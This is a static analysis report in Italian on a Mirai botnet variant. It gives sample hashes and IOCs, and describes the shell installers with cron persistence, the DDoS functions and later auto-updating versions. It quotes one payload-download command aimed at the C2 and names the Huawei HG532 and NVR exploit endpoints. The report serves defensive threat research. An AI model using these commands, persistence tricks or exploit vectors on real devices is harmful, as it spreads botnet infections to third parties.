# 50 — Mirai "S" multi-architettura con installatore e watchdog cron

Analisi solo statica (2026-12-21): nessun campione eseguito, nessun server contattato.

## Campioni

| File | Dimensione | SHA-256 |
|---|---:|---|
| `ee568d094e54cab5_http_.Sarm` | 632956 B | `ee568d094e54cab5c7cb3556c1d7be9c7b394958234487a2807fa5eb4441b998` |
| `bf5ed028dc349159_http_.Sarm64` | 787392 B | `bf5ed028dc349159851f3331537dca6bbc8e2968b5e3a64428a085f0b4d8b6a9` |
| `fbf570e36d7e7ccb_http_.Sarmhf` | 500396 B | `fbf570e36d7e7ccb7dfea3fb5e472ed3288827abf3259c0d63a9611bb3d6f7f0` |
| `216073b37d99b4c6_http_.Smips` | 673196 B | `216073b37d99b4c6cd3d30aae3f893de9dd1a5a22f091075b2a3f0402ed7a8b8` |
| `3218916d96983915_http_.Smipsel` | 674976 B | `3218916d9698391590c4fa5bcdce9f008fd4e775d5508f2936eaabb51803a499` |
| `12446f4447a0ed55_http_.Sppc` | 790504 B | `12446f4447a0ed55a40c304a50ae81cd49d621f95908acce72e4a3a5ea743173` |
| `5c5ed8280b042e4d_http_.Sx86` | 790988 B | `5c5ed8280b042e4dce98f23161a88aa655d41d8dc7020074d85f9647ff78e0ef` |
| `6378c681f725451e_http_.Sx86_64` | 809112 B | `6378c681f725451ebc00b8c2a73f4de489db3a3f2bb38ec4829be3d5f747f7c1` |
| `cb195faf0c2feba3_http_x` | 54488 B | `cb195faf0c2feba3a8eb883c0b9d7373d11844049c6e614b592a7bc8bd6abe01` |
| `46719b086d52de1a_http_mv` | 1481 B | `46719b086d52de1a0ab71e1c9390327890bda147dc86346e42bdda46cbb4ecf3` |
| `51f4ba8c5a6a4d2c_http_mv` | 1475 B | `51f4ba8c5a6a4d2c8324f70e5f1907d78b2d808e84208d3cc856db7471bba71a` |
| `71c58904e17ed3f6_http_xid` | 1482 B | `71c58904e17ed3f65462e2eff614d8ecc2d3f1da7b15b2762bda7139e27b95cc` |
| `98d2f9b6f2908305_http_z` | 165 B | `98d2f9b6f290830522cb3dad2d555aa6bc54ff3f000adcfdd87a6a030c5c914e` |
| `cb56e99a4f2c629e_http_nomp` | 2514 B | `cb56e99a4f2c629e08c1f3a87a76ee72c452fa7912c44aee3dc2d605ffb6abfd` |

## Catena di infezione

Gli script (`mv`, `xid`, `nomp`, `z`) scaricano `.S<arch>` da `hxxp://2[.]26[.]145[.]136/m/` secondo `uname -m` (x86_64, x86, arm64, armhf/arm, mips, mipsel, ppc), lo salvano come `.m` in una cartella scrivibile (`/tmp`, `/var/tmp`, `/dev/shm`, `/run`, `/mnt`, `/home`) e lo avviano con `setsid`/`nohup`. Il commento negli script dice: *"Installateur bot Mirai (CNC port 118, bots 57899)"*.

- **Persistenza:** riga di cron ogni minuto che riscarica `/mv` ed esegue (`crontab` e, se scrivibili, `/etc/crontabs/root`, `/etc/crontab`, `/var/spool/cron/…`). Le versioni più recenti (`xid`, `nomp`) salvano un identificativo di installazione (`/tmp/.mid`, `ID=9701224`) e un PID (`.mp`), scelgono la cartella provando a eseguire uno script di prova, ricavano l'architettura da `/proc/cpuinfo` se `uname` manca, e dichiarano `: force reinstall`.
- **`z`:** variante breve che scarica `/ex/w_<arch>` e `/m/.Sx86_64`, avvia `mxSx86_64` e richiama `/ex/done`.

## Binari `.S*` (8 architetture)

Non strippati. Tabella di configurazione ricostruita (XOR a chiave singola `0x04`):

| Voce | Valore |
|---|---|
| C2 | `2[.]26[.]145[.]136` |
| Stringhe | `TSource Engine Query`, percorsi `/dev/watchdog*`, `/proc/`, `/exe`, `/fd` |

Funzioni (nomi originali): attacchi `attack_tcp_syn`, `attack_tcp_ack`, `attack_tcppsh`, `attack_tcpsack`, `attack_tcpstream`, `attack_udp_plain`, `attack_udprand`, `attack_udphex`, `attack_udp_vse`, `attack_udp_openvpn`, `attack_udp_custom`, `attack_gre_ip`, `attack_wraflood`, `attack_handshake`; difesa e controllo `anti_gdb_entry`, `defend_binary`, `ensure_single_instance`, `huawei_kill`, `nvr_scanner_kill`, `killer_kill_by_port`, `ioctl_keepalive`. Non c'è uno scanner Telnet: il bot è solo per attacchi.

## `x` (54.488 B)

x86-64 statico strippato; stessa tabella (C2 `2[.]26[.]145[.]136`, `TSource Engine Query`, watchdog) e stringhe `/var/Sofia` (percorso dei DVR XiongMai) e `Hello, World!`. Sembra una build più vecchia/ridotta del bot.

## Loader nella build PowerPC (aggiornamento 2026-12-21)

Solo `.Sppc` (`12446f4447a0ed55`) contiene in chiaro due exploit che scaricano da un altro server, `147[.]28[.]134[.]21`:

- **Huawei HG532** (`0x7bef7`, `POST /ctrlt/DeviceUpgrade_1`): scarica `/.Smips` in `/tmp/.slax` e lo avvia con argomento `huawei`;
- **NVR** (`0x7c236`, `GET /upgrade_handle.php?cmd=…`, porta 5000): scarica `/.Sarm7` e lo avvia con argomento `nvr`.

Le altre build non contengono questo indirizzo. Per questa build non vale quindi la conclusione "solo per attacchi" riportata sopra: include codice di diffusione, ma non è verificato che venga richiamato.

## IOC

`2[.]26[.]145[.]136` (staging HTTP, C2); `147[.]28[.]134[.]21` (loader degli exploit, solo `.Sppc`); file `.m`, `.mp`, `.mid`, `/tmp/.mid`; cron `…/mv`. Lo stesso blocco `2.26.0.0/16` ospita il pannello di IoTBot in cartella 37 (`2[.]26[.]252[.]218`): osservazione, non prova di un legame.

## Limiti

Porta e protocollo del C2 non verificati nel binario (la porta 118 viene dal commento dello script). Le 8 build sono decompilate in `decompiled/`.

## Aggiornamento 2026-12-22: build `.S*` ridotte e nuove versioni degli installatori
Analisi solo statica (2026-12-22): nessun campione eseguito, nessun server contattato.

| File | Dimensione | SHA-256 |
|---|---:|---|
| `02706688aa868fd0_http_.Smipsel` | 88524 B | `02706688aa868fd0507e49b7adca2e6f2516d08c739b2188257062e540565e84` |
| `06866aa6a423b81f_http_.Sarmhf` | 62608 B | `06866aa6a423b81f8a8d2dad9042d622b91105c1d47c94b00f15291cf40124d7` |
| `2236c893c7294964_http_.Sarm` | 62604 B | `2236c893c72949649d159775e20c86a541c15a913b348f993aae7d788aa5b2b8` |
| `3ea1af79d6b7e7bc_http_.Sarm64` | 58616 B | `3ea1af79d6b7e7bc6efc70b09b7770cbd974740627b60e14b21461871a222bd7` |
| `a70da7ed71a7c583_http_.Sx86_64` | 66864 B | `a70da7ed71a7c58363ccd80a94b8a594aa578780d8874373b942f895fec83dd6` |
| `f8c982bc9db31be0_http_.Smips` | 88460 B | `f8c982bc9db31be0a597bc9fced68be0a6680498700f8602ff3813ed6b3d736f` |
| `0b304cc3338bf5fb_http_mv` | 3268 B | `0b304cc3338bf5fbfbb62cad3a31890d8cffa757bc668a13ebf9e6d7fe4e8fa3` |
| `ad6b9905dee86004_http_mv` | 2557 B | `ad6b9905dee86004babf419c60ad1b3c2826fb23a88b527053af0026c0ea50a2` |
| `210c31b27795cc33_http_nomp` | 3384 B | `210c31b27795cc33ec6f712808d03bf2d4d1da77b327c4e291aa521338dc11f3` |
| `dd29e3796cb27f1d_http_nomp` | 3384 B | `dd29e3796cb27f1d795504a179aeb2873c35c9b6b226621b9e4cf8ffd0138f6e` |
| `597b8083ceaa0c32_http_multi` | 616 B | `597b8083ceaa0c329ce4aa7c00b526e3fe0f4ea46f6ea057eabde604304c39e7` |

**Build `.S*` ridotte (6 file, 58–88 KB).** Le versioni precedenti pesavano 500–800 KB. Queste sono ELF strippati (ARM, ARM64, armhf, MIPS big e little endian, x86-64) molto più piccoli, con la stessa tabella cifrata (XOR `0x04`): decodificata dal file intero risulta `2[.]26[.]145[.]136` e `TSource Engine Query` in tutte e sei. Le stringhe in chiaro mostrano gli stessi vettori della build maggiore: SOAP Huawei (`/ctrlt/DeviceUpgrade_1`, `wget -g 2[.]26[.]145[.]136 -l /tmp/.slax -r /.Shw`) e `upgrade_handle.php` per NVR (`/.Snvr`), con la cartella `/var/Sofia` (DVR XiongMai). Non sono state decompilate.

**Script.**

| Script | Differenza principale |
|---|---|
| `http_multi` (616 B) | script minimo: sceglie `.Sx86_64`, `.Sx86`, `.Sarm64`, `.Sarmhf`, `.Sarm`, `.Smipsel`, `.Smips` o `.Sppc` da `uname -m`, scarica `…/m/<file>?h=9701224` in `/tmp/.m` con `wget`, `busybox wget` o `curl` e lo avvia con argomento `m9701224` |
| `http_mv` (3.268 e 2.557 B) | installatore con watchdog cron: cerca una cartella scrivibile (`/tmp`, `/var/tmp`, `/dev/shm`, `/run`, `/mnt`, `/home`), salva l'ID in `.mid`, esce se un processo `/var/Sofia*` è già attivo (salvo `FORCE`) e si registra in crontab; versione da 3.268 B con rilevamento CPU da `/proc/cpuinfo` e più architetture |
| `http_nomp` (3.384 B, due copie con ID diverso) | stessa logica con `FORCE=1` impostato nello script: **termina** i processi con nome `/var/Sofia*` e reinstalla invece di uscire; ID `89728880631696` e `89728880623696` (le copie differiscono solo per l'ID) |

Il server di distribuzione è sempre `2[.]26[.]145[.]136`. Nessun IOC nuovo.

## Aggiornamento 2026-12-23: installatori con auto-aggiornamento (`V=20261222-l7c`)
Analisi solo statica (2026-12-23): nessun campione eseguito, nessun server contattato.

| File | Dimensione | SHA-256 |
|---|---:|---|
| `40c06fbd303e78b5_http_nomp` | 4140 B | `40c06fbd303e78b5ce9b2e98d5c6328adf3e2ed841e0dbda31f10ac54980ea70` |
| `c0815eed9515df97_http_mv` | 4024 B | `c0815eed9515df9720375fbf9853ce2c386f458346f4b59c60198f915f69e312` |

`http_mv` (4.024 B) e `http_nomp` (4.140 B, ID `89728880631696`) aggiungono rispetto alle versioni precedenti: numero di versione `V=20261222-l7c` salvato in `.bv`; ID letto da molte cartelle (`/tmp`, `/var/tmp`, `/dev/shm`, `/run`, `/var/run`, `/mnt`, `/home`) e riscritto in `.mid` in cinque; **auto-update**: se `.bv` non coincide con `V` imposta `FORCE=1`, **uccide i processi `/var/Sofia*`** e reinstalla. Il commento ora dice «+ auto-update». Stesso server `2[.]26[.]145[.]136`, nessun IOC nuovo.

## Aggiornamento 2026-12-26: installatore `selfweb2` e loader con ID di campagna

Analisi solo statica (2026-12-28): nessun campione eseguito.

| File | Dimensione | SHA-256 |
|---|---:|---|
| `dac6d8634498b3ba_http_a` | 4959 B | `dac6d8634498b3bacbc87463d7b6b8a72057f7bde782f4bf9d30fad0db93ef4b` |
| `f5dd4de3278cd928_http_inst` | 1145 B | `f5dd4de3278cd928aa70402250fac7580dc9864aad2cb950b6445d21bea2964a` |

- **`http_a`** (4.959 B): nuova versione dell'installatore Mirai con `V=20261222-selfweb2` (le precedenti `http_mv`/`http_nomp` erano `V=20261222-l7c`): stesso schema (heartbeat `/hb` ogni 60 s, directory scrivibile con prova di esecuzione, scarico di `/m/<arch>?h=<ID>`, cron `* * * * *` che riesegue `/mv`, controllo che non giri già `/var/Sofia*` o `/home/.hkd*`), con ID bot opzionale letto da `.mid`.
- **`http_inst`** (1.145 B): loader breve per l'ID di campagna `89728880623696`: heartbeat `hb`, chiamata `/mv/89728880623696/a`, poi scarica ed esegue in `/tmp` le nove build `.Smipsel`, `.Smips`, `.Sarm`, `.Sarmhf`, `.Sarm64`, `.Sx86_64`, `.Sx86`, `.Ssh4`, `.Sppc` (`/m/<nome>?h=89728880623696`, argomento `m89728880623696`) e infine `/mv/89728880623696/b2`.

IOC: server `2[.]26[.]145[.]136` (già in elenco); ID `89728880623696`; `V=20261222-selfweb2`.
